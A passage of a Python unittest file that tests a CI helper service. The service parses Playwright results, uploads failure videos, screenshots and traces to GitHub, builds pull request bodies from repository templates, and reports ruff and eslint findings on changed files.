        passed = {"attachments": [{"name": "video", "path": "/nowhere/passed.webm"}]}
        report = {"suites": [{"file": "ac.spec.js", "specs": [{"title": "AC1: x", "tests": [{"status": "flaky", "results": [failed, passed]}]}]}]}
        (entry,) = srv._parse_report(report)
        self.assertEqual(entry["status"], "flaky")
        self.assertEqual(entry["video"], "/nowhere/passed.webm")
        self.assertEqual(entry["failed_video"], "/nowhere/failed.webm")

    def test_a_spec_that_passed_first_time_has_no_failed_video(self):
        passed = {"attachments": [{"name": "video", "path": "/nowhere/passed.webm"}]}
        (entry,) = srv._parse_report(_report(("AC1: x", "expected", {"results": [passed]})))
        self.assertEqual(entry["status"], "passed")
        self.assertNotIn("failed_video", entry)

    def test_a_flaky_changed_behavior_spec_is_not_run_on_the_base(self):
        run_dir = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, run_dir, ignore_errors=True)
        head = [{"title": f"AC{n} @changed-behavior", "file": f"ac{n}.spec.js", "status": status}
                for n, status in ((1, "passed"), (2, "flaky"))]
        with open(os.path.join(run_dir, "results-head.json"), "w") as fh:
            json.dump(head, fh)
        self.assertEqual(srv._specs_worth_running_on_base(run_dir), (["ac1.spec.js"], ["ac2.spec.js"]))


class TestUploadFailedTry(unittest.TestCase):
    def setUp(self):
        self.specs = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.specs, ignore_errors=True)
        self.run_dir = os.path.join(self.specs, "run1")
        out = os.path.join(self.run_dir, "out-1")
        os.makedirs(out)
        for name in ("passed.webm", "failed.webm", "other.webm"):
            with open(os.path.join(out, name), "wb") as fh:
                fh.write(b"webm")
        results = [
            {"criterion": "AC1", "status": "flaky", "viewport": "desktop", "video": os.path.join(out, "passed.webm"), "failed_video": os.path.join(out, "failed.webm")},
            {"criterion": "AC2", "status": "passed", "viewport": "desktop", "video": os.path.join(out, "other.webm")},
        ]
        with open(os.path.join(self.run_dir, "results-head.json"), "w") as fh:
            json.dump(results, fh)

    def upload(self):
        sent = []

        def fake_http(method, url, token, data=None, headers=None, timeout=300):
            if method == "GET":
                return 200, {"id": 7}
            name = urllib.parse.parse_qs(urllib.parse.urlparse(url).query)["name"][0]
            sent.append(name)
            return 201, {"url": f"https://github.com/user-attachments/assets/{name}"}

        args = {"run_id": "run1", "repository": "ONE-F-M/x", "pr_number": 5, "token": "ghs_abc"}
        with patch.object(srv, "SPECS_DIR", self.specs), patch.object(srv, "_http", side_effect=fake_http):
            return srv.upload_videos("x", args), sent

    def test_a_flaky_criterion_uploads_both_videos_and_marks_the_failed_try(self):
        answer, sent = self.upload()
        self.assertEqual(answer["status"], "videos_uploaded")
        self.assertEqual(sorted(sent), ["AC1-failed-try.webm", "AC1.webm", "AC2.webm"])
        failed = [u for u in answer["uploads"] if u.get("attempt") == "failed"]
        self.assertEqual([(u["criterion"], u["url"].rsplit("/", 1)[1]) for u in failed], [("AC1", "AC1-failed-try.webm")])
        self.assertNotIn("check", failed[0])
        passed = [u for u in answer["uploads"] if "attempt" not in u]
        self.assertEqual(sorted(u["criterion"] for u in passed), ["AC1", "AC2"])
        self.assertTrue(all("check" in u for u in passed))

    def test_a_run_without_a_flaky_spec_uploads_one_video_per_criterion_as_before(self):
        path = os.path.join(self.run_dir, "results-head.json")
        with open(path) as fh:
            results = json.load(fh)
        results[0].update(status="passed", failed_video=None)
        with open(path, "w") as fh:
            json.dump(results, fh)
        answer, sent = self.upload()
        self.assertEqual(sorted(sent), ["AC1.webm", "AC2.webm"])
        self.assertTrue(all("attempt" not in u for u in answer["uploads"]))

    def test_the_failed_try_video_is_deleted_with_the_others(self):
        answer, _sent = self.upload()
        self.assertEqual(answer["deleted"], 3)


def _attachments(**paths):
    return [{"name": name, "path": path} for name, path in paths.items()]


class TestFailureEvidence(unittest.TestCase):
    def test_a_failed_spec_keeps_the_screenshot_the_trace_and_the_step_that_failed(self):
        run = {"error": {"message": "boom"}, "attachments": _attachments(video="/o/v.webm", screenshot="/o/s.png", trace="/o/t.zip"),
               "steps": [{"title": "Check the form", "error": {"message": "x"}, "steps": [{"title": "expect.toHaveText", "error": {"message": "x"}}]}]}
        report = {"suites": [{"file": "ac.spec.js", "specs": [{"title": "AC1: x", "tests": [{"status": "unexpected", "results": [run, run]}]}]}]}
        (entry,) = srv._parse_report(report)
        self.assertEqual((entry["screenshot"], entry["trace"], entry["failing_step"]), ("/o/s.png", "/o/t.zip", "expect.toHaveText"))

    def test_without_steps_the_step_is_the_file_and_line_of_the_error(self):
        run = {"error": {"message": "boom"}, "errorLocation": {"file": "/run/ac.spec.js", "line": 12}, "attachments": _attachments(screenshot="/o/s.png")}
        report = {"suites": [{"specs": [{"title": "AC1: x", "tests": [{"status": "unexpected", "results": [run]}]}]}]}
        (entry,) = srv._parse_report(report)
        self.assertEqual(entry["failing_step"], "ac.spec.js:12")
        self.assertNotIn("trace", entry)

    def test_a_spec_that_passed_or_was_flaky_keeps_no_screenshot_or_trace(self):
        failed = {"error": {"message": "boom"}, "attachments": _attachments(video="/o/f.webm", screenshot="/o/s.png", trace="/o/t.zip")}
        passed = {"attachments": _attachments(video="/o/p.webm")}
        for status, runs in (("expected", [passed]), ("flaky", [failed, passed])):
            report = {"suites": [{"specs": [{"title": "AC1: x", "tests": [{"status": status, "results": runs}]}]}]}
            (entry,) = srv._parse_report(report)
            for key in ("screenshot", "trace", "failing_step"):
                self.assertNotIn(key, entry, status)


class TestUploadFailureEvidence(unittest.TestCase):
    def setUp(self):
        self.specs = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.specs, ignore_errors=True)
        self.run_dir = os.path.join(self.specs, "run1")
        self.out = os.path.join(self.run_dir, "out-head")
        os.makedirs(self.out)
        self.files = {name: os.path.join(self.out, name) for name in ("ok.webm", "bad.webm", "bad.png", "bad.zip", "bad-m.png")}
        for path in self.files.values():
            with open(path, "wb") as fh:
                fh.write(b"x")
        self.results = [
            {"criterion": "AC1", "status": "passed", "viewport": "desktop", "video": self.files["ok.webm"]},
            {"criterion": "AC2", "status": "failed", "viewport": "desktop", "video": self.files["bad.webm"],
             "screenshot": self.files["bad.png"], "trace": self.files["bad.zip"], "failing_step": "expect.toHaveText"},
        ]
        self.save()

    def save(self):
        with open(os.path.join(self.run_dir, "results-head.json"), "w") as fh:
            json.dump(self.results, fh)

    def upload(self, refuse=()):
        sent = []

        def fake_http(method, url, token, data=None, headers=None, timeout=300):
            if method == "GET":
                return 200, {"id": 7}
            name = urllib.parse.parse_qs(urllib.parse.urlparse(url).query)["name"][0]
            sent.append(name)
            if name.endswith(tuple(refuse)):
                return 500, {"message": "no"}
            return 201, {"url": f"https://github.com/user-attachments/assets/{name}"}

        args = {"run_id": "run1", "repository": "ONE-F-M/x", "pr_number": 5, "token": "ghs_abc"}
        with patch.object(srv, "SPECS_DIR", self.specs), patch.object(srv, "_http", side_effect=fake_http):
            return srv.upload_videos("x", args), sent

    def test_a_failed_criterion_uploads_its_screenshot_and_trace_with_its_video(self):
        answer, sent = self.upload()
        self.assertEqual(sorted(sent), ["AC1.webm", "AC2-failure.png", "AC2-trace.zip", "AC2.webm"])
        kinds = {(u["criterion"], u.get("kind", "video")) for u in answer["uploads"]}
        self.assertEqual(kinds, {("AC1", "video"), ("AC2", "video"), ("AC2", "screenshot"), ("AC2", "trace")})
        self.assertNotIn("not_uploaded", answer)
        self.assertEqual(answer["deleted"], 5)

    def test_a_run_where_every_spec_passed_uploads_no_screenshot_or_trace(self):
        self.results = self.results[:1]
        self.save()
        _answer, sent = self.upload()
        self.assertEqual(sent, ["AC1.webm"])

    def test_a_screenshot_that_does_not_upload_is_reported_and_the_videos_still_go(self):
        answer, _sent = self.upload(refuse=(".png",))
        self.assertEqual(answer["status"], "videos_uploaded")
        self.assertEqual([(m["criterion"], m["kind"]) for m in answer["not_uploaded"]], [("AC2", "screenshot")])
        self.assertEqual(sorted(u["criterion"] for u in answer["uploads"] if "kind" not in u), ["AC1", "AC2"])
        self.assertIn("trace", {u.get("kind") for u in answer["uploads"]})

    def test_a_spec_that_failed_only_at_phone_size_gives_the_phone_size_screenshot(self):
        self.results[1]["viewport"] = "mobile"
        self.results[1]["screenshot"] = self.files["bad-m.png"]
        self.results.insert(1, {"criterion": "AC2", "status": "passed", "viewport": "desktop", "video": self.files["bad.webm"]})
        self.save()
        self.assertEqual(srv._failure_evidence(self.run_dir)["AC2"]["screenshot"], self.files["bad-m.png"])

    def test_a_file_that_is_missing_or_empty_is_left_out(self):
        os.remove(self.files["bad.png"])
        open(self.files["bad.zip"], "wb").close()
        self.assertEqual(srv._failure_evidence(self.run_dir), {})


_TEMPLATE = "## Describe your changes\n\n<!-- say what -->\n\n## Checklist\n\n- [ ] Tests added\n"
_SANDBOX_ARGS = "Sandbox arguments - pass these EXACT values on every sandbox tool call: target_app: x"


class TestPrBodyFollowsTheTemplate(unittest.TestCase):
    def setUp(self):
        self.bench_dir = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.bench_dir, ignore_errors=True)
        self.app_dir = os.path.join(self.bench_dir, "apps", "processa")
        os.makedirs(self.app_dir)

    def _write(self, rel_path, text):
        path = os.path.join(self.app_dir, rel_path)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as fh:
            fh.write(text)

    def _body(self, description="Fix the thing.", report="Changed a.py to fix it."):
        sent = []

        def fake_request(method, url, token, ok=(200,), json_body=None):
            sent.append((method, url, json_body))
            if method == "GET" and "/git/ref/heads/" in url:
                return {"object": {"sha": "base-sha"}}
            if method == "POST" and url.endswith("/pulls"):
                return {"html_url": "https://github.com/ONE-F-M/processa/pull/9", "number": 9}
            return {}

        with patch.object(srv, "BENCH_DIR", self.bench_dir), patch.object(
            srv, "_repo_for_local_clone", return_value="ONE-F-M/processa"
        ), patch.object(srv, "_github_request", side_effect=fake_request), patch.object(
            srv, "_pending_paths", return_value={"a.py"}
        ):
            _, err = srv._open_pr(
                "processa", "staging", description, {"a.py": "x"}, "gh-token", "corr-1", report,
                work_item_id="WI-1",
            )
        self.assertIsNone(err)
        return next(b for m, u, b in sent if m == "POST" and u.endswith("/pulls"))["body"]

    def test_a_root_template_gives_its_headings_in_order_with_the_summary_under_describe(self):
        self._write("pull_request_template.md", _TEMPLATE)
        body = self._body()
        self.assertLess(body.index("## Describe your changes"), body.index("## Checklist"))
        self.assertLess(body.index("## Checklist"), body.index("## Files changed"))
        self.assertLess(body.index("## Files changed"), body.index("## Testing"))
        describe = body.split("## Describe your changes")[1].split("## Checklist")[0]
        self.assertIn("Changed a.py to fix it.", describe)
        self.assertIn("- [ ] Tests added", body)  # a heading the summary lacks keeps the template's text
        self.assertIn("Work Item: **WI-1**", body)

    def test_a_template_in_dot_github_is_used(self):
        self._write(".github/pull_request_template.md", _TEMPLATE)
        body = self._body()
        self.assertIn("## Describe your changes\n\nChanged a.py to fix it.", body)

    def test_a_summary_section_with_the_same_heading_fills_that_heading(self):
        self._write("pull_request_template.md", _TEMPLATE)
        body = self._body(report="## checklist\n\n- [x] Tests added\n\n## Describe your changes\n\nDid it.")
        self.assertIn("## Describe your changes\n\nDid it.", body)
        self.assertIn("## Checklist\n\n- [x] Tests added", body)

    def test_without_a_template_the_body_is_the_summary_and_the_files_changed(self):
        body = self._body()
        self.assertTrue(body.startswith("Work Item: **WI-1**"))
        self.assertIn("Changed a.py to fix it.", body)
        self.assertIn("## Files changed\n\n- `a.py`", body)
        self.assertIn("## Testing", body)

    def _open(self, summary):
        run_ctx = {"git_branch": "staging", "work_item_description": "Fix it.", "github_token": "t", "correlation_id": "c"}
        with patch.object(srv, "BENCH_DIR", self.bench_dir), patch.object(
            srv, "_collect_changed_files", return_value={"a.py": "x"}
        ), patch.object(srv, "_tree_fingerprint", return_value="tree-1"), patch.object(
            srv, "_tests_for_tree", return_value=(True, "", "", [])
        ), patch.object(srv, "_open_pr", return_value=("https://github.com/x/y/pull/1", None)) as open_pr, patch.object(
            srv, "_template_asked", set()
        ) as asked:
            first = srv._tool_open_pull_request("processa", {"summary": summary}, run_ctx)
            second = srv._tool_open_pull_request("processa", {"summary": summary}, run_ctx)
        return first, second, open_pr, asked

    def test_a_summary_without_the_template_headings_is_sent_back_once_to_fill_it(self):
        self._write(".github/pull_request_template.md", _TEMPLATE)
        first, second, open_pr, _ = self._open("Changed a.py to fix it.")
        self.assertTrue(first["error"].startswith(srv.PR_TEMPLATE_REFUSAL))
        self.assertIn(".github/pull_request_template.md", first["error"])
        self.assertEqual(second["pr_url"], "https://github.com/x/y/pull/1")
        open_pr.assert_called_once()

    def test_a_summary_under_the_template_headings_opens_the_pull_request_first_time(self):
        self._write("pull_request_template.md", _TEMPLATE)
        first, _, open_pr, asked = self._open("## Describe your changes\n\nDid it.\n\n## Checklist\n\n- [x] Tests added")
        self.assertEqual(first["pr_url"], "https://github.com/x/y/pull/1")
        self.assertEqual(asked, set())
        self.assertEqual(open_pr.call_count, 2)

    def test_without_a_template_the_pull_request_opens_first_time(self):
        first, _, open_pr, _ = self._open("Changed a.py to fix it.")
        self.assertEqual(first["pr_url"], "https://github.com/x/y/pull/1")
        self.assertEqual(open_pr.call_count, 2)

    def test_the_sandbox_arguments_are_not_in_the_body(self):
        for template in (None, _TEMPLATE):
            if template:
                self._write("pull_request_template.md", template)
            body = self._body(description=_SANDBOX_ARGS)
            self.assertNotIn("Sandbox arguments", body)
            self.assertNotIn("EXACT values", body)
            self.assertNotIn("## Work order", body)
            self.assertNotIn("Opened automatically", body)


class TestOpenPullRequestStatusFollowsTheTests(unittest.TestCase):
    def _callback_body(self, result):
        payload = {
            "correlation_id": "corr-1", "action": "open_pull_request", "target_app": "processa",
            "git_branch": "staging", "work_item_description": "Fix it.", "work_item_id": "WI-1",
            "github_token": "t", "args": {}, "callback_url": "https://processa.example.com/cb",
        }
        with patch.object(srv, "_head_branch_for", return_value="WI-1"), patch.object(
            srv, "_checkout_or_create_head_branch", return_value=(True, "")
        ), patch.object(srv, "_changed_paths", return_value=[]), patch.object(
            srv, "_needs_migrate", return_value=False
        ), patch.object(srv, "_set_status"), patch.object(
            srv, "_tool_open_pull_request", return_value=result
        ), patch.object(srv, "_post_callback") as post:
            srv.run_single_action_job(payload)
        return post.call_args.args[1]

    def test_a_pr_with_failing_tests_reports_tests_failed_and_keeps_the_pr(self):
        body = self._callback_body({"pr_url": "https://github.com/ONE-F-M/processa/pull/9", "tests_passed": False})
        self.assertEqual(body["status"], "tests_failed")
        self.assertEqual(body["pr_url"], "https://github.com/ONE-F-M/processa/pull/9")
        self.assertFalse(body["tests_passed"])

    def test_a_pr_with_passing_tests_reports_tests_passed(self):
        body = self._callback_body({"pr_url": "https://github.com/ONE-F-M/processa/pull/9", "tests_passed": True})
        self.assertEqual(body["status"], "tests_passed")

    def test_a_pr_with_no_test_run_reports_tests_not_run(self):
        body = self._callback_body({"pr_url": "https://github.com/ONE-F-M/processa/pull/9", "tests_passed": None})
        self.assertEqual((body["status"], body["test_outcome"]), ("tests_not_run", "not_run"))
        self.assertIsNone(body["tests_passed"])

    def test_no_pr_reports_tests_failed(self):
        body = self._callback_body({"error": "push refused", "tests_passed": True})
        self.assertEqual(body["status"], "tests_failed")


def _completed(stdout="", code=0, stderr=""):
    return srv.subprocess.CompletedProcess("c", code, stdout, stderr)


class TestLintRunsOnTheChangedFilesOnly(unittest.TestCase):
    def setUp(self):
        self.bench = tempfile.mkdtemp()
        self.app = os.path.join(self.bench, "apps", "processa")
        os.makedirs(self.app)
        self.addCleanup(shutil.rmtree, self.bench)
        bench = patch.object(srv, "BENCH_DIR", self.bench)
        bench.start()
        self.addCleanup(bench.stop)

    def _file(self, rel, text=""):
        path = os.path.join(self.app, rel)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as handle:
            handle.write(text)

    def _lint(self, changed, run=None, ruff="/usr/local/bin/ruff"):
        with patch.object(srv, "_changed_paths", return_value=changed), patch.object(
            srv, "_pending_paths", return_value=set()
        ), patch.object(srv.shutil, "which", return_value=ruff), patch.object(srv, "_run", return_value=run) as run_mock:
            return srv._lint_changed("processa", "staging"), run_mock

    def _ruff_report(self, name="a.py"):
        return srv.json.dumps([{
            "code": "F841", "message": "Local variable `x` is assigned to but never used",
            "filename": os.path.join(self.app, name), "location": {"row": 3, "column": 5},
        }])

    def test_a_ruff_finding_on_a_changed_file_is_reported_with_file_line_and_rule(self):
        self._file("pyproject.toml", "[tool.ruff]\nline-length = 110\n")
        self._file("a.py")
        self._file("untouched.py")
        lint, run = self._lint(["a.py"], _completed(self._ruff_report(), 1))
        self.assertFalse(lint["passed"])
        self.assertEqual(lint["findings"], [{"file": "a.py", "line": 3, "rule": "F841", "message": "Local variable `x` is assigned to but never used"}])
        self.assertEqual(lint["summary"], "Lint: failed")
        self.assertIn("a.py", run.call_args.args[0])
        self.assertNotIn("untouched.py", run.call_args.args[0])

    def test_a_clean_changed_file_passes(self):
        self._file("ruff.toml", "line-length = 110\n")
        self._file("a.py")
        lint, _run = self._lint(["a.py"], _completed("[]"))
        self.assertTrue(lint["passed"])
        self.assertEqual(lint["summary"], "Lint: passed")

    def test_a_missing_ruff_is_not_run_with_the_reason_and_runs_nothing(self):
        self._file("pyproject.toml", "[tool.ruff]\n")
        self._file("a.py")
        lint, run = self._lint(["a.py"], ruff=None)
        self.assertIsNone(lint["passed"])
        self.assertIn("Lint: not run", lint["summary"])
        self.assertIn("ruff is not installed", lint["summary"])
        run.assert_not_called()

    def test_a_repo_without_ruff_configuration_is_not_run(self):
        self._file("pyproject.toml", "[project]\nname = 'x'\n")
        self._file("a.py")
        lint, run = self._lint(["a.py"], _completed("[]"))
        self.assertIsNone(lint["passed"])
        self.assertIn("no ruff configuration", lint["summary"])
        run.assert_not_called()

    def test_a_deleted_file_is_not_linted(self):
        lint, run = self._lint(["gone.py"], _completed("[]"))
        self.assertIsNone(lint["passed"])
        self.assertIn("no Python or JavaScript files changed", lint["summary"])
        run.assert_not_called()

    def test_an_eslint_finding_on_a_changed_vue_file_joins_the_same_section(self):
        self._file("frontend/eslint.config.mjs")
        self._file("frontend/node_modules/.bin/eslint")
        self._file("frontend/src/A.vue")
        report = srv.json.dumps([{
            "filePath": os.path.join(self.app, "frontend/src/A.vue"),
            "messages": [{"line": 7, "column": 1, "message": "'x' is defined but never used", "ruleId": "no-unused-vars"}],
        }])
        lint, run = self._lint(["frontend/src/A.vue"], _completed(report, 1))
        self.assertFalse(lint["passed"])
        self.assertEqual(lint["findings"][0]["file"], "frontend/src/A.vue")
        self.assertEqual((lint["findings"][0]["line"], lint["findings"][0]["rule"]), (7, "no-unused-vars"))
        self.assertIn("src/A.vue", run.call_args.args[0])

    def test_eslint_without_node_modules_is_not_run(self):
        self._file("frontend/eslint.config.mjs")
        self._file("frontend/src/A.vue")
        lint, run = self._lint(["frontend/src/A.vue"], _completed("[]"))
        self.assertIsNone(lint["passed"])
        self.assertIn("no node_modules", lint["summary"])
        run.assert_not_called()

    def test_the_run_tests_result_carries_the_lint_section_next_to_the_tests(self):
        lint = {"passed": False, "findings": [], "not_run": [], "summary": "Lint: failed"}
        with patch.object(srv, "_tests_for_tree", return_value=(True, "out", "", [])), patch.object(
            srv, "_lint_for_tree", return_value=lint
        ):
            result = srv._tool_run_tests("processa", {}, "staging")
        self.assertTrue(result["passed"])
        self.assertEqual(result["lint"], lint)

    def test_the_pull_request_body_shows_lint_under_the_tests_and_still_opens_when_it_failed(self):
        lint = {"passed": False, "summary": "Lint: failed", "not_run": [],
                "findings": [{"file": "a.py", "line": 3, "rule": "F841", "message": "unused"}]}
        calls = []

        def fake(method, url, token, ok=(200, 201), json_body=None):
            calls.append((method, url, json_body))
            return {"html_url": "https://github.com/x/y/pull/7", "number": 7}

        with patch.object(srv, "_repo_for_local_clone", return_value="x/y"), patch.object(
            srv, "_github_request", side_effect=fake
        ), patch.object(srv, "_pending_paths", return_value=set()):
            pr_url, err = srv._open_pr("processa", "staging", "Fix.", {"a.py": "x"}, "t", "c", "done", lint=lint)
        body = next(c[2]["body"] for c in calls if c[0] == "POST" and c[1].endswith("/pulls"))
        self.assertEqual((pr_url, err), ("https://github.com/x/y/pull/7", None))
        self.assertIn("Tests passed.", body)
        self.assertIn("Lint: failed", body)
        self.assertIn("`a.py:3` F841 unused", body)

    def test_an_unchanged_tree_is_linted_once(self):
        srv._lint_results.clear()
        with patch.object(srv, "_tree_fingerprint", return_value="t1"), patch.object(
            srv, "_lint_changed", return_value={"passed": True}
        ) as lint:
            srv._lint_for_tree("processa", "staging")
            srv._lint_for_tree("processa", "staging")
        lint.assert_called_once()
